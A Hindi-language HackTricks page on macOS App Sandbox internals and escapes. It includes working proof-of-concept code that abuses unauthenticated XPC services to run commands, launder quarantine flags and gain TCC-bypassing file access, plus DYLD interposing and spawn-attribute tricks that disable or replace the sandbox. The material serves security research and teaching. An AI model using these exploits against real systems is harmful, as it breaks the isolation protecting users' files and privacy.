# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOS सैंडबॉक्स डीबग और बायपास

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>सैंडबॉक्स लोड होने की प्रक्रिया

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>चित्र स्रोत: <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

पिछली छवि में देखा जा सकता है कि **सैंडबॉक्स कैसे लोड होगा** , जब **`com.apple.security.app-sandbox`** एंटाइटलमेंट वाला कोई ऐप्लिकेशन चलाया जाता है।

कंपाइलर बाइनरी से `/usr/lib/libSystem.B.dylib` लिंक करेगा।

इसके बाद, **`libSystem.B`** कई फ़ंक्शन कॉल करता है, जब तक कि **`xpc_pipe_routine`** ऐप्लिकेशन के एंटाइटलमेंट **`securityd`** को नहीं भेज देता। Securityd जाँचता है कि प्रक्रिया को सैंडबॉक्स के अंदर क्वारंटीन किया जाना चाहिए या नहीं और, यदि हाँ, तो उसे क्वारंटीन कर देता है।\
अंत में, **`__sandbox_ms`** को कॉल करके सैंडबॉक्स सक्रिय किया जाता है, जो **`__mac_syscall`** को कॉल करता है।<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>संभावित बायपास

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>क्वारंटीन एट्रिब्यूट को बायपास करना

सैंडबॉक्स में चल रही प्रक्रियाओं द्वारा बनाई गई **फ़ाइलों** में **क्वारंटीन एट्रिब्यूट** जोड़ा जाता है, ताकि सैंडबॉक्स से बाहर निकलने से रोका जा सके: अगर आप कोई नया ऐप्लिकेशन छोड़कर उसे लॉन्च करने की कोशिश करते हैं, तो क्वारंटीन फ़्लैग उसे रोक देता है। इसलिए, **अगर आप क्वारंटीन एट्रिब्यूट के *बिना* कोई फ़ाइल या फ़ोल्डर छोड़ सकते हैं, तो आप App Sandbox से बाहर निकल सकते हैं** — बस `.app` बंडल छोड़ें और उसे `open` से लॉन्च करें, क्योंकि नया लॉन्च किया गया प्रोसेस LaunchServices के तहत चलता है, आपके सैंडबॉक्स के तहत नहीं।

**बिना क्वारंटीन वाली फ़ाइल छोड़ने** का भरोसेमंद तरीका है कि **किसी दूसरी प्रक्रिया से आपके लिए फ़ाइल बनवाई जाए**। Mickey Jin के [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) में बताए अनुसार, **App Sandbox** छोड़ी गई फ़ाइलों पर क्वारंटीन लगाता है, लेकिन **Service Sandbox के तहत चलने वाली XPC सेवाएँ ऐसा नहीं करतीं**। इसलिए, कई ऐसी XPC सेवाओं का इस्तेमाल, जिनमें प्रमाणीकरण नहीं होता, "क्वारंटीन लॉन्डरिंग" प्रिमिटिव के तौर पर किया जा सकता था:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) और **CVE-2023-32414** (`ArchiveService`): सैंडबॉक्स किए गए ऐप से मिला आर्काइव चुनी हुई जगह पर निकालते हैं और निकाली गई सामग्री पर **क्वारंटीन xattr लागू नहीं करते**।
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): `submitSignpostDataWithConfig:` में पाथ ट्रैवर्सल के कारण **बिना क्वारंटीन के मनमानी डायरेक्टरियाँ** बनाई जा सकती थीं, जो कंटेनर के बाहर पूरे `.app` बंडल की संरचना बनाने के लिए पर्याप्त है।
- **CVE-2024-27864** (`diskimagescontroller.xpc`): क्वारंटीन किए गए DMG को अटैच करता है, लेकिन **परिणामी डिवाइस को क्वारंटीन नहीं करता**, इसलिए माउंट किए गए वॉल्यूम में मौजूद ऐप लॉन्च किए जा सकते हैं।

> [!TIP]
> आर्काइव से निकालने पर आम तौर पर **एक्ज़िक्यूटेबल अनुमति बिट हट जाता है**। CVE-2023-27944 में इस्तेमाल किया गया उपाय यह था कि बंडल के मुख्य एक्ज़िक्यूटेबल के रूप में, किसी मौजूदा हस्ताक्षरित सिस्टम बाइनरी (जैसे `/System/Library/CoreServices/Automator Application Stub`) का **सिमलिंक** रखा जाए। इससे छोड़ी गई फ़ाइल पर `+x` की ज़रूरत के बिना भी वह लॉन्च करने योग्य रहती है।

> [!CAUTION]
> इसके काम करने की वजह यह है कि जाँच **लॉन्च की जा रही चीज़ के फ़्लैग** के आधार पर होती है: *“जब Finder या GUI से कोई ऐप या अन्य एक्ज़िक्यूटेबल कोड चलाया जाता है, तो macOS उसे लोड करने से पहले उसका क्वारंटीन फ़्लैग जाँचता है”*, और उसके बाद ही *“उसे Gatekeeper को पूरी ‘पहली बार चलाने’ वाली सुरक्षा जाँचों के लिए सौंपा जाता है”* ([व्याख्या: क्वारंटीन](https://eclecticlight.co/2021/12/11/explainer-quarantine/))। जिस बंडल को आप लॉन्च करते हैं, उस पर कोई फ़्लैग न होने का मतलब है Gatekeeper की जाँच नहीं होगी — और यही वह प्रिमिटिव है जो ऊपर दिए गए CVE उपलब्ध कराते हैं।<sup>[[5]](#references)</sup>
>
> ध्यान दें कि अगर किसी `.app` बंडल को चलाने की अनुमति पहले ही मिल चुकी है (उसमें “चलाने की अनुमति” फ़्लैग वाला क्वारंटीन xattr मौजूद है), तो आप उसका भी दुरुपयोग कर सकते हैं... लेकिन अब आप **`.app`** बंडल के अंदर नहीं लिख सकते, जब तक कि आपके पास कुछ विशेषाधिकार वाले TCC परमिशन न हों (जो सैंडबॉक्स के अंदर आपको नहीं मिलेंगे)।

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Open कार्यक्षमता का दुरुपयोग

[**Word सैंडबॉक्स बायपास के पिछले उदाहरणों**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) में देखा जा सकता है कि सैंडबॉक्स को बायपास करने के लिए **`open`** CLI कार्यक्षमता का दुरुपयोग कैसे किया जा सकता है।


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>लॉन्च एजेंट/डेमन

भले ही कोई एप्लिकेशन **सैंडबॉक्स में चलने के लिए बनाया गया हो** (`com.apple.security.app-sandbox`), फिर भी सैंडबॉक्स को बायपास करना संभव है, उदाहरण के लिए, यदि उसे किसी LaunchAgent (`~/Library/LaunchAgents`) से **चलाया जाए**।\
[**इस पोस्ट**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818) में बताए अनुसार, यदि आप सैंडबॉक्स में चल रहे किसी एप्लिकेशन के साथ स्थायित्व हासिल करना चाहते हैं, तो उसे LaunchAgent के रूप में स्वचालित रूप से चलाया जा सकता है और संभवतः DyLib पर्यावरण चरों के ज़रिए दुर्भावनापूर्ण कोड इंजेक्ट किया जा सकता है।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>ऑटो स्टार्ट स्थानों का दुरुपयोग

यदि सैंडबॉक्स में चल रही कोई प्रक्रिया ऐसी जगह **लिख** सकती है जहाँ **बाद में कोई बिना सैंडबॉक्स वाला एप्लिकेशन बाइनरी चलाने वाला हो**, तो वहाँ बाइनरी रखकर ही वह **सैंडबॉक्स से बाहर निकल** सकेगी। ऐसे स्थानों के अच्छे उदाहरण हैं `~/Library/LaunchAgents` या `/System/Library/LaunchDaemons`।

इसके लिए आपको **2 चरणों** की भी आवश्यकता पड़ सकती है: किसी **अधिक अनुमतिपूर्ण सैंडबॉक्स** वाली प्रक्रिया (`file-read*`, `file-write*`) से अपना कोड चलवाएँ, जो वास्तव में ऐसी जगह लिखेगा जहाँ उसे **सैंडबॉक्स के बिना चलाया जाएगा**।

**ऑटो स्टार्ट स्थानों** के बारे में यह पेज देखें:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>अन्य प्रक्रियाओं का दुरुपयोग

यदि उस सैंडबॉक्स प्रक्रिया से आप कम प्रतिबंधात्मक सैंडबॉक्स (या बिना सैंडबॉक्स) में चल रही अन्य प्रक्रियाओं से **छेड़छाड़ कर सकते हैं** , तो आप उनके सैंडबॉक्स में जा सकेंगे:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>उपलब्ध सिस्टम और उपयोगकर्ता Mach सेवाएँ

सैंडबॉक्स, प्रोफ़ाइल `application.sb` में परिभाषित XPC के ज़रिए कुछ **Mach सेवाओं** के साथ संचार की अनुमति भी देता है। यदि आप इनमें से किसी सेवा का **दुरुपयोग** कर पाते हैं, तो संभव है कि आप **सैंडबॉक्स से बाहर निकल** सकें।

[इस तकनीकी विवरण](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) में बताए अनुसार, Mach सेवाओं की जानकारी `/System/Library/xpc/launchd.plist` में रखी जाती है। उस फ़ाइल में `<string>System</string>` और `<string>User</string>` खोजकर सभी सिस्टम और उपयोगकर्ता Mach सेवाएँ ढूँढ़ी जा सकती हैं।<sup>[[4]](#references)</sup>

इसके अलावा, `bootstrap_look_up` को कॉल करके जाँचा जा सकता है कि कोई Mach सेवा सैंडबॉक्स वाले एप्लिकेशन के लिए उपलब्ध है या नहीं:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>उपलब्ध PID Mach सेवाएँ

इन Mach सेवाओं का पहली बार [इस तकनीकी विवरण में सैंडबॉक्स से बाहर निकलने](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) के लिए दुरुपयोग किया गया था। उस समय, एप्लिकेशन और उसके फ़्रेमवर्क के लिए आवश्यक **सभी XPC सेवाएँ** ऐप के PID डोमेन में दिखाई देती थीं (ये वे Mach सेवाएँ हैं जिनका `ServiceType` `Application` होता है)।<sup>[[4]](#references)</sup>

**PID डोमेन XPC सेवा से संपर्क करने** के लिए, ऐप के भीतर इसे इस तरह की एक पंक्ति से रजिस्टर करना ही पर्याप्त है:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

इसके अलावा, `System/Library/xpc/launchd.plist` में `<string>Application</string>` खोजकर सभी **Application** Mach सेवाएँ ढूँढ़ी जा सकती हैं।

मान्य XPC सेवाएँ ढूँढ़ने का एक और तरीका यहाँ मौजूद सेवाओं को देखना है:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

इस तकनीक का दुरुपयोग करने के कई उदाहरण [**मूल तकनीकी विवरण**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) में मिल सकते हैं; हालाँकि, नीचे कुछ संक्षिप्त उदाहरण दिए गए हैं।<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

यह सेवा हमेशा `YES` लौटाकर हर XPC कनेक्शन की अनुमति देती है, और `runTask:arguments:withReply:` विधि मनमाने पैरामीटर के साथ मनमाना कमांड चलाती है।

एक्सप्लॉइट "इतना आसान था":

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

इस XPC सेवा ने हमेशा `YES` लौटाकर हर क्लाइंट को अनुमति दी, और `createZipAtPath:hourThreshold:withReply:` विधि ने एक फ़ोल्डर का पथ स्वीकार किया और उसे ZIP फ़ाइल में संपीड़ित किया।

इसलिए, एक नकली ऐप फ़ोल्डर संरचना बनाकर उसे संपीड़ित करना, फिर उसे विघटित करके निष्पादित करना संभव है, जिससे सैंडबॉक्स से बाहर निकला जा सकता है, क्योंकि नई फ़ाइलों में क्वारंटीन एट्रिब्यूट नहीं होगा।

एक्सप्लॉइट था:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

यह XPC सेवा `extendAccessToURL:completion:` विधि के माध्यम से XPC क्लाइंट को किसी भी URL पर पढ़ने और लिखने की पहुँच देती है; यह किसी भी कनेक्शन को स्वीकार करती है। चूँकि XPC सेवा के पास FDA है, इसलिए इन अनुमतियों का दुरुपयोग करके TCC को पूरी तरह बायपास करना संभव है।

एक्सप्लॉइट था:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>स्थिर संकलन और गतिशील लिंकिंग

[**इस शोध**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) में सैंडबॉक्स को बायपास करने के 2 तरीके मिले। चूँकि **libSystem** लाइब्रेरी लोड होने पर यूज़रस्पेस से सैंडबॉक्स लागू होता है। अगर कोई बाइनरी इसे लोड करने से बच सकती, तो उस पर सैंडबॉक्स कभी लागू नहीं होता:<sup>[[2]](#references)</sup>

- अगर बाइनरी **पूरी तरह स्थिर रूप से संकलित** होती, तो वह उस लाइब्रेरी को लोड करने से बच सकती थी।
- अगर **बाइनरी को कोई भी लाइब्रेरी लोड करने की ज़रूरत नहीं होती** (क्योंकि लिंकर भी libSystem में होता है), तो उसे libSystem लोड करने की ज़रूरत नहीं पड़ती।

### <span class="translation-source-anchor" id="shellcodes"></span>शेलकोड

ध्यान दें कि ARM64 में **शेलकोड को भी** `libSystem.dylib` से लिंक करना पड़ता है:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>विरासत में न मिलने वाले प्रतिबंध

जैसा कि इस राइटअप के **[बोनस भाग](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** में समझाया गया है, सैंडबॉक्स के इस तरह के प्रतिबंध को:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

उदाहरण के लिए, एक नई प्रक्रिया चलाकर बायपास किया जा सकता है:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

हालाँकि, ज़ाहिर है, यह नई प्रक्रिया पैरेंट प्रक्रिया से एंटाइटलमेंट या विशेषाधिकार विरासत में नहीं पाएगी।

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>स्पॉन एट्रिब्यूट के साथ विरासत में मिले सैंडबॉक्स को बदलना (पुराने macOS में)

एक सामान्य `posix_spawn()` चाइल्ड अपने पैरेंट का सैंडबॉक्स विरासत में पाता है। फ़रवरी 2026 के फ़िक्स से पहले के macOS बिल्ड में, सैंडबॉक्स में चल रहा पैरेंट इसके बजाय **अंतर्निर्मित प्रोफ़ाइल का नाम** `Sandbox` MAC नीति को `posix_spawnattr_setmacpolicyinfo_np()` के ज़रिए दे सकता था। तब चाइल्ड को पैरेंट के प्रतिबंधों *के बजाय* वह प्रोफ़ाइल मिलती थी। अंतर्निहित `no-network` प्रोफ़ाइल फिर भी उपयोगकर्ता की होम डायरेक्टरी तक पहुँच की अनुमति देती थी, इसलिए `/bin/bash` जैसा चाइल्ड उन फ़ाइलों पर काम कर सकता था जिन तक App Sandbox वाले पैरेंट की पहुँच नहीं थी। यह [LaunchServices के `open` मार्ग](#not-inherited-restrictions) से अलग है, जहाँ एक अलग सेवा प्रक्रिया शुरू करती है। सामान्य इनपुट मार्ग के लिए [MACF नीति-विशिष्ट स्पॉन एट्रिब्यूट](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input) देखें।<sup>[[7]](#references)</sup>

किसी **प्रभावित, अलग-थलग macOS होस्ट** पर सीमा की जाँच करने के लिए, होम डायरेक्टरी में ऐप कंटेनर के बाहर एक हानिरहित कैनरी बनाएँ। पहले सामान्य `posix_spawn()` का उपयोग करके और फिर `no-network` चुनने वाले Sandbox स्पॉन-एट्रिब्यूट ब्लॉब के साथ, पहले से सैंडबॉक्स किए गए पैरेंट से उसी चाइल्ड को चलाएँ; फिर तुलना करें कि क्या चाइल्ड कैनरी को पढ़ सकता है। निम्नलिखित अंश में Siguza के [नमूना लॉन्चर](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) की निजी `sandbox_spawnattr_t` परिभाषा और फ़ंक्शन घोषणाओं का उपयोग किया गया है। इसे किसी टेस्ट ऐप में शामिल करते समय सामान्य त्रुटि-प्रबंधन जोड़ें।<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

`posix_spawn()` का सफलतापूर्वक लौटना एस्केप का प्रमाण नहीं है: **चाइल्ड की प्रभावी फ़ाइल-पहुँच** की तुलना सामान्य-चाइल्ड बेसलाइन से करें। पैच किए गए सिस्टम पहले से सैंडबॉक्स किए गए कॉलर द्वारा अनुरोधित बिल्ट-इन प्रोफ़ाइल को तब तक अस्वीकार करते हैं, जब तक उसमें निजी `com.apple.private.security.sandbox-spawnattrs` एंटाइटलमेंट न हो। इस ऐतिहासिक व्यवहार को मौजूदा बायपास न समझें।<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>एंटाइटलमेंट

ध्यान दें कि कुछ **कार्रवाइयों** की **सैंडबॉक्स द्वारा अनुमति** हो सकती है, यदि किसी ऐप्लिकेशन के पास कोई विशिष्ट **एंटाइटलमेंट** हो, जैसे:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>इंटरपोस्टिंग बायपास

**इंटरपोस्टिंग** के बारे में अधिक जानकारी के लिए देखें:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>सैंडबॉक्स को रोकने के लिए `_libsecinit_initializer` को इंटरपोस्ट करें

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>सैंडबॉक्स को रोकने के लिए `__mac_syscall` को इंटरपोस्ट करें

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>lldb से सैंडबॉक्स को डीबग और बायपास करें

आइए एक ऐसा ऐप्लिकेशन कंपाइल करें जिसे सैंडबॉक्स किया जाना चाहिए:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

फिर ऐप कंपाइल करें:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> ऐप फ़ाइल **`~/Desktop/del.txt`** को **पढ़ने** की कोशिश करेगा, जिसकी **सैंडबॉक्स अनुमति नहीं देगा**।\
> वहाँ एक फ़ाइल बनाएँ, क्योंकि सैंडबॉक्स बायपास होने पर ऐप उसे पढ़ सकेगा:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

आइए यह देखने के लिए ऐप्लिकेशन को डीबग करें कि सैंडबॉक्स कब लोड होता है:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
